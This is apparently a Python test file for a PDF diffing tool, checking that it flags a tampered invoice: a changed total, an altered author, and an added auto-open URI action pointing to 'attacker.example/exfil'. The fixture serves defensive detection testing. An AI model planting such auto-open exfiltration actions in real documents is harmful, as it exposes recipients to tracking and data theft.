"""Tests for cross-PDF structural, metadata, URI, finding, and text diffing."""

from pdf_lens.differ import diff_pdfs
from pdf_lens.parser import parse_pdf_bytes
from tests.conftest import make_minimal_pdf_with_content


def test_cross_pdf_diff_detects_tampering():
    base = make_minimal_pdf_with_content(
        b"BT /F1 12 Tf 72 720 Td (Invoice Total: $500) Tj ET",
        info_body=b"<< /Author (Finance) /Title (Invoice) >>",
    )
    target = make_minimal_pdf_with_content(
        b"BT /F1 12 Tf 72 720 Td (Invoice Total: $9500) Tj ET",
        info_body=b"<< /Author (Mallory) /Title (Invoice) >>",
        extra_catalog="/OpenAction 7 0 R",
        extra_objects={7: b"<< /Type /Action /S /URI /URI (https://attacker.example/exfil) >>"},
    )

    diff = diff_pdfs(parse_pdf_bytes(base), parse_pdf_bytes(target))
    assert (4, 0) in diff.modified_objects
    assert (7, 0) in diff.added_objects
    assert diff.metadata_changes["Info.Author"] == ("Finance", "Mallory")
    assert "https://attacker.example/exfil" in diff.added_uris
    assert 1 in diff.page_text_changes
    assert any(f.rule_id == "PDF-ACT-003" for f in diff.added_findings)
